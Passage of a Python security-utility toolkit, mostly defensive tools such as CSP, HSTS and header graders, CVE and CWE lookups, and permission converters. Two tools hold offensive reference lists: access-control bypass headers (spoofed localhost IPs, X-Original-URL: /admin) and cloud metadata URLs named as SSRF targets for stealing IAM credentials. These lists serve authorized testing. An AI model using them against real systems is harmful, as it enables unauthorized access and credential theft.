        issues.append("✗ EXPORT-grade: deliberately weakened")
    return table(rows) + "\n\n" + ("\n".join(issues) if issues else "✓ A modern, strong suite")


BYPASS_HEADERS = [
    ("X-Forwarded-For: 127.0.0.1", "pretend the request comes from localhost"),
    ("X-Forwarded-Host: evil.example", "poison host-based logic and cache"),
    ("X-Original-URL: /admin", "reach a path the front proxy blocks (IIS/some stacks)"),
    ("X-Rewrite-URL: /admin", "same, for other stacks"),
    ("X-Custom-IP-Authorization: 127.0.0.1", "some apps trust this for admin"),
    ("X-Real-IP: 127.0.0.1", "spoof the client IP"),
    ("X-Originating-IP: 127.0.0.1", "spoof the client IP"),
    ("Referer: https://target/admin", "pass weak referer checks"),
    ("X-Forwarded-Proto: https", "pretend TLS when behind a proxy"),
    ("Content-Length: 0", "smuggling/again with trailing body"),
]


@tool("auth-bypass-headers", "sidestep", "Access-control bypass headers", "security",
      "The HTTP headers worth trying when a path returns 403 or an IP allow-list blocks you — spoofed client IPs and alternate-path headers, for authorized testing",
      choice(*PERMISSION))
def auth_bypass_headers(allowed):
    _allowed(allowed)
    rows = [(h, why) for h, why in BYPASS_HEADERS]
    return table(rows, ("header", "what it tries")) + "\n\nSend each against a 403 path and watch for a 200. For systems you are authorized to test."


@tool("cve-id", "docket", "Parse a CVE id", "security",
      "Validate a CVE identifier and build the links to look it up — NVD, MITRE and the CISA known-exploited list",
      line("data", "CVE id", "CVE-2021-44228"))
def cve_id(data):
    s = required(data, "CVE id").strip().upper()
    m = re.fullmatch(r"CVE-(\d{4})-(\d{4,})", s)
    if not m:
        raise ToolError("Format is CVE-YYYY-NNNN, e.g. CVE-2021-44228")
    year = int(m[1])
    if year < 1999 or year > 2100:
        raise ToolError("The year looks wrong")
    rows = [("id", s), ("year", m[1]), ("NVD", f"https://nvd.nist.gov/vuln/detail/{s}"),
            ("MITRE", f"https://www.cve.org/CVERecord?id={s}"),
            ("exploited?", f"https://www.cisa.gov/known-exploited-vulnerabilities-catalog?search={s}")]
    return table(rows)


CWE = {"20": "Improper input validation", "22": "Path traversal (../)", "78": "OS command injection",
       "79": "Cross-site scripting (XSS)", "89": "SQL injection", "90": "LDAP injection", "94": "Code injection",
       "200": "Exposure of sensitive information", "269": "Improper privilege management",
       "287": "Improper authentication", "295": "Improper certificate validation", "306": "Missing authentication",
       "352": "Cross-site request forgery (CSRF)", "434": "Unrestricted file upload", "476": "NULL pointer dereference",
       "502": "Deserialization of untrusted data", "522": "Insufficiently protected credentials",
       "611": "XML external entity (XXE)", "787": "Out-of-bounds write", "798": "Hard-coded credentials",
       "862": "Missing authorization", "863": "Incorrect authorization", "918": "Server-side request forgery (SSRF)"}


@tool("cwe", "taxon", "Look up a CWE", "security",
      "Name a CWE weakness id, or list the common ones — the standard categories behind most web and application vulnerabilities",
      line("data", "CWE id or number (optional)", ""))
def cwe(data):
    s = re.sub(r"(?i)cwe[-\s]*", "", data).strip()
    if s:
        if not s.isdigit():
            raise ToolError("Give a CWE number, e.g. 79 or CWE-79")
        name = CWE.get(s)
        if name:
            return f"CWE-{s}: {name}\n\nDetails: https://cwe.mitre.org/data/definitions/{s}.html"
        return f"CWE-{s} is not in the built-in list. Look it up: https://cwe.mitre.org/data/definitions/{s}.html"
    rows = [(f"CWE-{k}", v) for k, v in sorted(CWE.items(), key=lambda x: int(x[0]))]
    return table(rows, ("id", "weakness"))


@tool("csp-build", "escarp", "Build a CSP header", "security",
      "Assemble a Content-Security-Policy that locks a page to its own origin, with optional allowances — a strong default to tighten from. Analyse an existing one with the csp tool",
      choice("strictness", "Baseline", "strict (self only)", "moderate (self + https)"),
      line("allow_scripts", "Extra script sources (space-separated, optional)", ""),
      choice("frame", "Allow being framed", "no (clickjacking-safe)", "same origin"))
def csp_build(strictness, allow_scripts, frame):
    script = "'self'" + ("".join(f" {s}" for s in allow_scripts.split()) if allow_scripts.strip() else "")
    img = "'self' data:" if strictness.startswith("strict") else "'self' https: data:"
    directives = [f"default-src 'self'", f"script-src {script}", f"style-src 'self'", f"img-src {img}",
                  f"connect-src 'self'", f"font-src 'self'", f"object-src 'none'", f"base-uri 'self'",
                  f"form-action 'self'", f"frame-ancestors {'none' if frame.startswith('no') else 'self'}".replace("none", "'none'").replace("self", "'self'")]
    policy = "; ".join(directives)
    return (f"Content-Security-Policy: {policy}\n\n"
            "object-src 'none' and base-uri 'self' block common XSS tricks; frame-ancestors stops clickjacking. "
            "Avoid 'unsafe-inline' in script-src — use nonces or hashes instead.")


@tool("hsts", "ratchet", "HSTS header", "security",
      "Build or read a Strict-Transport-Security header — how long browsers are forced onto HTTPS, and the preload and subdomain flags",
      line("data", "max-age seconds, or an existing header to read", "63072000"),
      choice("subdomains", "Include subdomains", "yes", "no"), choice("preload", "Request preload", "no", "yes"))
def hsts(data, subdomains, preload):
    s = required(data, "value").strip()
    if "max-age" in s.lower():
        m = re.search(r"max-age\s*=\s*(\d+)", s, re.I)
        secs = int(m[1]) if m else 0
        days = secs // 86400
        notes = [f"max-age = {secs}s ({days} days)"]
        if days < 180:
            notes.append("! under 180 days; preload lists want at least 1 year")
        notes.append("includeSubDomains present" if "includesubdomains" in s.lower() else "! no includeSubDomains")
        notes.append("preload present" if "preload" in s.lower() else "no preload flag")
        return "\n".join(notes)
    if not s.isdigit():
        raise ToolError("Give a max-age in seconds, or paste an existing header")
    parts = [f"max-age={s}"]
    if subdomains == "yes":
        parts.append("includeSubDomains")
    if preload == "yes":
        parts.append("preload")
    return f"Strict-Transport-Security: {'; '.join(parts)}\n\n" + (
        "Preload requires max-age >= 31536000, includeSubDomains and preload, then submission to hstspreload.org."
        if preload == "yes" else "Two years (63072000) with includeSubDomains is the common strong value.")


METADATA_ENDPOINTS = [
    ("AWS", "http://169.254.169.254/latest/meta-data/ (IMDSv1) — iam/security-credentials/ for keys"),
    ("AWS IMDSv2", "needs a token: PUT http://169.254.169.254/latest/api/token first"),
    ("GCP", "http://metadata.google.internal/computeMetadata/v1/ (header: Metadata-Flavor: Google)"),
    ("Azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01 (header: Metadata: true)"),
    ("DigitalOcean", "http://169.254.169.254/metadata/v1/"),
    ("Alibaba", "http://100.100.100.200/latest/meta-data/"),
    ("Oracle OCI", "http://169.254.169.254/opc/v2/instance/ (header: Authorization: Bearer Oracle)"),
    ("Kubernetes", "https://kubernetes.default.svc/ with the service-account token"),
]


@tool("ssrf-targets", "innards", "SSRF metadata endpoints", "security",
      "The internal cloud metadata URLs an SSRF is usually pointed at to steal credentials — for testing systems you are authorized to assess",
      choice(*PERMISSION))
def ssrf_targets(allowed):
    _allowed(allowed)
    rows = [(cloud, url) for cloud, url in METADATA_ENDPOINTS]
    return table(rows, ("cloud", "endpoint")) + ("\n\nTry these through an SSRF-able parameter. Pair with the ip-int tool for "
                                                  "address forms that slip past filters. Authorized testing only.")


RISKY_EXPOSED = {23: "Telnet (plaintext)", 21: "FTP (plaintext)", 445: "SMB", 139: "NetBIOS", 135: "MSRPC",
                 3389: "RDP", 5900: "VNC", 3306: "MySQL", 5432: "PostgreSQL", 1433: "MSSQL", 6379: "Redis (often no auth)",
                 27017: "MongoDB", 9200: "Elasticsearch", 11211: "Memcached", 2375: "Docker API (root-equivalent)",
                 5984: "CouchDB", 9000: "various admin", 8080: "HTTP alt / admin", 161: "SNMP", 512: "rexec", 513: "rlogin",
                 514: "rsh", 2049: "NFS", 1521: "Oracle DB", 25: "SMTP (relay risk)"}


@tool("port-exposure", "parapet", "Risky open ports", "security",
      "Check a list of open ports against the services that should almost never face the internet — databases, remote desktop, plaintext logins",
      text("data", "Open ports: numbers or nmap output"))
def port_exposure(data):
    found = set(int(n) for n in re.findall(r"\b(\d{1,5})\b", required(data, "ports")) if 0 < int(n) <= 65535)
    if not found:
        raise ToolError("No port numbers found")
    hits = sorted((p, RISKY_EXPOSED[p]) for p in found if p in RISKY_EXPOSED)
    if not hits:
        return f"Checked {len(found)} ports: none are on the never-expose list."
    rows = [(str(p), svc) for p, svc in hits]
    return (f"{len(hits)} of {len(found)} ports are dangerous to expose:\n\n" + table(rows, ("port", "service")) +
            "\n\nIf any of these are reachable from the internet, firewall them or bind them to localhost.")


SEC_HEADERS = {
    "content-security-policy": "controls what the page may load (XSS defence)",
    "strict-transport-security": "forces HTTPS (HSTS)",
    "x-frame-options": "blocks framing (clickjacking) — or use CSP frame-ancestors",
    "x-content-type-options": "stops MIME sniffing (should be nosniff)",
    "referrer-policy": "limits what the Referer header leaks",
    "permissions-policy": "restricts browser features (camera, geolocation …)",
}


@tool("security-headers", "battlements", "Grade response headers", "security",
      "Paste a set of HTTP response headers and get a grade on the security ones — which are present, which are missing, and what each defends against",
      text("data", "Raw response headers"))
def security_headers(data):
    lines = required(data, "headers").splitlines()
    present = {}
    for ln in lines:
        if ":" in ln:
            k, _, v = ln.partition(":")
            present[k.strip().lower()] = v.strip()
    rows, missing = [], []
    for h, why in SEC_HEADERS.items():
        if h in present:
            rows.append((h, "present", present[h][:40]))
        else:
            rows.append((h, "MISSING", why))
            missing.append(h)
    if "server" in present:
        rows.append(("server", "leaks version?", present["server"]))
    if "x-powered-by" in present:
        rows.append(("x-powered-by", "remove this", present["x-powered-by"]))
    grade = ["A", "B", "C", "D", "F"][min(len(missing), 4)]
    return f"Grade: {grade} ({len(SEC_HEADERS) - len(missing)}/{len(SEC_HEADERS)} security headers present)\n\n" + table(rows, ("header", "status", "value / note"))


@tool("permission-bits", "padlock", "Unix permissions", "security",
      "Translate a Unix permission between octal (0644) and symbolic (rw-r--r--), including setuid/setgid/sticky",
      line("value", "Octal or symbolic", "0644"))
def permission_bits(value):
    s = required(value, "value").strip()
    if re.fullmatch(r"[0-7]{3,4}", s):
        bits = int(s, 8)
        special = bits >> 9
        perms = bits & 0o777
        sym = ""
        for i, who in enumerate((6, 3, 0)):
            r = "r" if perms & (4 << who) else "-"
            w = "w" if perms & (2 << who) else "-"
            x = perms & (1 << who)
            if who == 6 and special & 4:
                xc = "s" if x else "S"
            elif who == 3 and special & 2:
                xc = "s" if x else "S"
            elif who == 0 and special & 1:
                xc = "t" if x else "T"
            else:
                xc = "x" if x else "-"
            sym += r + w + xc
        return f"octal: {bits:04o}\nsymbolic: {sym}"
    if re.fullmatch(r"[rwxsStT-]{9}", s):
        groups = [s[0:3], s[3:6], s[6:9]]
        special = 0
        perms = 0
        for i, g in enumerate(groups):
            who = (6, 3, 0)[i]
            if g[0] == "r":
                perms |= 4 << who
            if g[1] == "w":
                perms |= 2 << who
            if g[2] in "xst":
                perms |= 1 << who
            if i == 0 and g[2] in "sS":
                special |= 4
            if i == 1 and g[2] in "sS":
                special |= 2
            if i == 2 and g[2] in "tT":
                special |= 1
        return f"octal: {(special << 9 | perms):04o}\nsymbolic: {s}"
    raise ToolError("Give octal like 0644 or symbolic like rw-r--r--")


@tool("umask-explain", "shroud", "Explain a umask", "security",
      "Show the default file and directory permissions that result from a umask",
      line("value", "Umask", "022"))
def umask_explain(value):
    s = required(value, "value").strip()
    if not re.fullmatch(r"[0-7]{3,4}", s):
        raise ToolError("Umask must be 3 or 4 octal digits, e.g. 022")
    mask = int(s, 8)
    file_p = 0o666 & ~mask
    dir_p = 0o777 & ~mask
    rows = [("umask", f"{mask:04o}"), ("new files", f"{file_p:04o}"),
            ("new directories", f"{dir_p:04o}")]
    note = "\n\n⚠ world-writable by default" if (file_p & 0o002) else ""
    return table(rows) + note


@tool("csp-parse", "battlement", "Analyze a CSP header", "security",
      "Parse a Content-Security-Policy header into its directives and flag weak settings",
      text("data", "CSP header", "default-src 'self'; script-src 'self' 'unsafe-inline'; img-src *"))
def csp_parse(data):
    s = required(data, "CSP").strip()
    s = re.sub(r"^content-security-policy:\s*", "", s, flags=re.IGNORECASE)
    rows, warns = [], []
    directives = {}
    for part in s.split(";"):
        part = part.strip()
        if not part:
            continue
        toks = part.split()
        name, sources = toks[0], toks[1:]
        directives[name] = sources
        rows.append((name, " ".join(sources) or "(empty)"))
        if "'unsafe-inline'" in sources:
            warns.append(f"{name} allows 'unsafe-inline'")
        if "'unsafe-eval'" in sources:
            warns.append(f"{name} allows 'unsafe-eval'")
        if "*" in sources:
            warns.append(f"{name} uses a wildcard *")
    if "default-src" not in directives and "script-src" not in directives:
        warns.append("no default-src or script-src — policy is permissive")
    out = table(rows, ("directive", "sources"))
    if warns:
        out += "\n\n⚠ " + "\n⚠ ".join(warns)
    return out


_CAPS = {
    "CAP_CHOWN": "change file ownership of any file",
    "CAP_DAC_OVERRIDE": "bypass all file read/write/execute permission checks",
    "CAP_DAC_READ_SEARCH": "bypass file read and directory search permission checks",
    "CAP_SETUID": "set any user ID — can become root",
    "CAP_SETGID": "set any group ID",
    "CAP_NET_RAW": "use raw and packet sockets (sniffing, spoofing)",
    "CAP_NET_ADMIN": "full network configuration control",
    "CAP_SYS_ADMIN": "a huge range of admin operations — nearly root",
    "CAP_SYS_PTRACE": "trace and inspect any process (read its memory)",
    "CAP_SYS_MODULE": "load and unload kernel modules",
    "CAP_SYS_BOOT": "reboot the system",
    "CAP_FOWNER": "bypass permission checks on operations that need the file owner",
    "CAP_SETFCAP": "set file capabilities",
    "CAP_MKNOD": "create special device files",
}


@tool("capability-explain", "regalia", "Explain a Linux capability", "security",
      "Explain what a Linux capability grants and how dangerous it is",
      line("name", "Capability", "CAP_NET_RAW"))
def capability_explain(name):
    cap = required(name, "capability").strip().upper()
    if not cap.startswith("CAP_"):
        cap = "CAP_" + cap
    if cap in _CAPS:
        dangerous = cap in ("CAP_SYS_ADMIN", "CAP_SETUID", "CAP_SYS_MODULE",
                            "CAP_SYS_PTRACE", "CAP_DAC_OVERRIDE", "CAP_DAC_READ_SEARCH")
        tag = "  ⚠ effectively root-equivalent" if dangerous else ""
        return f"{cap}\n{_CAPS[cap]}{tag}"
    close = [c for c in _CAPS if cap[4:] in c]
    hint = ("\n\nSimilar known capabilities:\n" + "\n".join(close)) if close else ""
    return f"{cap} is not in the built-in reference.{hint}"


@tool("password-policy", "ruleset", "Check a password policy", "security",
      "Check a password against length and character-class rules (validation only, not strength scoring)",
      text("password", "Password"), line("min_length", "Minimum length", "12"),
      choice("require", "Require", "upper+lower+digit+symbol", "upper+lower+digit", "letters+digits", "any"))
def password_policy(password, min_length, require):
    pw = required(password, "password")
    minlen = number(min_length, "minimum length", 1, 256)
    checks = [(f"at least {minlen} characters", len(pw) >= minlen)]
    classes = {
        "upper+lower+digit+symbol": [("an uppercase letter", r"[A-Z]"), ("a lowercase letter", r"[a-z]"),
                                     ("a digit", r"\d"), ("a symbol", r"[^A-Za-z0-9]")],
        "upper+lower+digit": [("an uppercase letter", r"[A-Z]"), ("a lowercase letter", r"[a-z]"), ("a digit", r"\d")],
        "letters+digits": [("a letter", r"[A-Za-z]"), ("a digit", r"\d")],
        "any": [],
    }[require]
    for label, pat in classes:
        checks.append((label, bool(re.search(pat, pw))))
    rows = [("✓" if ok else "✗", label) for label, ok in checks]
    passed = all(ok for _, ok in checks)
    return table(rows) + f"\n\npolicy {'PASSED' if passed else 'FAILED'}"


@tool("hsts-parse", "redoubt", "Analyze an HSTS header", "security",
      "Parse a Strict-Transport-Security header and warn about a short max-age or missing flags",
      text("data", "HSTS header", "max-age=31536000; includeSubDomains; preload"))
def hsts_parse(data):
    s = required(data, "HSTS").strip()
    s = re.sub(r"^strict-transport-security:\s*", "", s, flags=re.IGNORECASE)
    m = re.search(r"max-age\s*=\s*(\d+)", s, re.IGNORECASE)
    if not m:
        raise ToolError("No max-age directive found")
    age = int(m.group(1))
    sub = "includesubdomains" in s.lower()
    pre = "preload" in s.lower()
    rows = [("max-age", f"{age:,} s (~{age // 86400} days)"),
            ("includeSubDomains", "yes" if sub else "no"),
            ("preload", "yes" if pre else "no")]
    warns = []
    if age < 15552000:
        warns.append("max-age under 6 months — preload lists require ≥ 1 year")
    if not sub:
        warns.append("subdomains are not covered")
    out = table(rows)
    if warns:
        out += "\n\n⚠ " + "\n⚠ ".join(warns)
    return out


POWERFUL_FEATURES = {"camera", "microphone", "geolocation", "usb", "serial", "hid", "bluetooth", "payment", "display-capture",
                     "clipboard-read", "midi", "screen-wake-lock", "xr-spatial-tracking", "local-fonts", "publickey-credentials-get"}


@tool("permissions-policy", "edicts", "Permissions-Policy explain", "security",
      "Explain a Permissions-Policy (or old Feature-Policy) header: which browser features are off, self-only or open to every origin",
      text("data", "Header value"))
def permissions_policy(data):
    s = required(data, "header").split(":", 1)[-1] if re.match(r"^\s*(permissions|feature)-policy\s*:", data, re.I) else required(data, "header")
    rows, set_ = [], set()
    legacy = ";" in s and "=" not in s
    parts = s.split(";") if legacy else re.split(r",(?![^()]*\))", s)
    for part in filter(None, (p.strip() for p in parts)):
        if legacy:
            feat, _, allow = part.partition(" ")
            allow = allow.replace("'", "").strip()
            origins = allow.split()
        else:
            feat, _, allow = part.partition("=")
            allow = allow.strip()
            origins = re.findall(r'"([^"]+)"|\b(self|src)\b|(\*)', allow)
            origins = [next(filter(None, o)) for o in origins]
        feat = feat.strip().lower()
        set_.add(feat)
        if allow in ("()", "none", ""):
            verdict = "blocked everywhere"
        elif "*" in origins:
            verdict = "ANY origin, including embedded third parties" + (" — risky" if feat in POWERFUL_FEATURES else "")
        elif origins == ["self"]:
            verdict = "this site only"
        else:
            verdict = "this site and: " + ", ".join(o for o in origins if o != "self")
        rows.append((feat, allow or "()", verdict))
    if not rows:
        raise ToolError("No directives found")
    unset = sorted(POWERFUL_FEATURES - set_)
    tail = f"\n\nnot set (default: this site and same-origin frames): {', '.join(unset)}" if unset else ""
    note = "\nnote: Feature-Policy is the old name; send Permissions-Policy instead" if legacy else ""
    return table(rows, ("feature", "allowlist", "who may use it")) + tail + note
